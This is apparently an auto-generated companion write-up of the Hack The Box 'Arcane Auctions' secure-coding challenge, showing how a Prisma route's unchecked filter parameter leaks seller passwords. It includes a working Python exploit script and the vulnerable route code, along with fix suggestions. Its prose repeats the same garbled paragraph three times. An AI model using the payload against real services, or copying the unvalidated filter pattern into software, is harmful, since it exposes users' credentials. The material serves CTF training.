# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0D160C963B303DB0`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: secure_coding/secure_coding_arcane_auctions/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/secure_coding/secure_coding_arcane_auctions/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Arcane Auctions 5th February 2025 Prepared By: Xclow3n Challenge Author(s): Xclow3n Difficulty: Easy

## Concept

Arcane Auctions 5th February 2025 Prepared By: Xclow3n Challenge Author(s): Xclow3n Difficulty: Easy

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Javascript code understanding.
- Basic understanding of ORM

## Tools

python, file

## Phases

### exploitation: Analyzing the source code and the report

Let us begin looking at the exploit file that is provided to us: We can here it simply extract password using ORM filtering. Looking at the /api/filter route defined in routes.js This line of code makes it vulnerable There are many ways to actually fix it, the easiest and simple ones are: not allowing include and select filters allow whitelist filters only Making changes to smb share and running the checker script. We get the flag

```python
#!/usr/bin/env python3
import requests
import sys

BASE_URL = "http://127.0.0.1"

def exploit_filter_password_leak():
    print("Attempting to exploit the filter endpoint to leak seller passwords...")
    payload = {
        "filter": {
            "select": {
                "seller": {
                    "select": {
                        "password": True
                    }
                }
            }
        }
    }
    
    try:
        response = requests.post(f"{BASE_URL}/api/filter", json=payload)
    except Exception as e:
        print("Request failed:", e)
    
    if response.status_code == 200:
        data = response.json()
        if isinstance(data, list):
            vulnerable = False
            for idx, item in enumerate(data):
                seller = item.get("seller")
                if seller and "password" in seller:
                    print(f"[VULNERABLE] Item {idx} - Exposed seller password: <REDACTED_SECRET>'password']}")
                    vulnerable = True
            if not vulnerable:
                print("No seller passwords were exposed in the response.")
        else:
            print("Unexpected response format:", data)
    else:
        print(f"Request failed with status code {response.status_code}: {response.text}")

if __name__ == "__main__":
    exploit_filter_password_leak()
```

### exploitation: Analyzing the source code and the report (command 2)

Let us begin looking at the exploit file that is provided to us: We can here it simply extract password using ORM filtering. Looking at the /api/filter route defined in routes.js This line of code makes it vulnerable There are many ways to actually fix it, the easiest and simple ones are: not allowing include and select filters allow whitelist filters only Making changes to smb share and running the checker script. We get the flag

```javascript
router.post('/api/filter', async (req, res) => {
  try {
    const filter = req.body.filter || {};
    const items = await prisma.item.findMany(filter);
    res.json(items);
  } catch (error) {
    console.error(error);
    res.status(500).json({ error: 'Filtering error' });
  }
});
```

### exploitation: Analyzing the source code and the report (command 3)

Let us begin looking at the exploit file that is provided to us: We can here it simply extract password using ORM filtering. Looking at the /api/filter route defined in routes.js This line of code makes it vulnerable There are many ways to actually fix it, the easiest and simple ones are: not allowing include and select filters allow whitelist filters only Making changes to smb share and running the checker script. We get the flag

```javascript
const filter = req.body.filter || {};
```

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `secure_coding/secure_coding_arcane_auctions/README.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/secure_coding/secure_coding_arcane_auctions/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
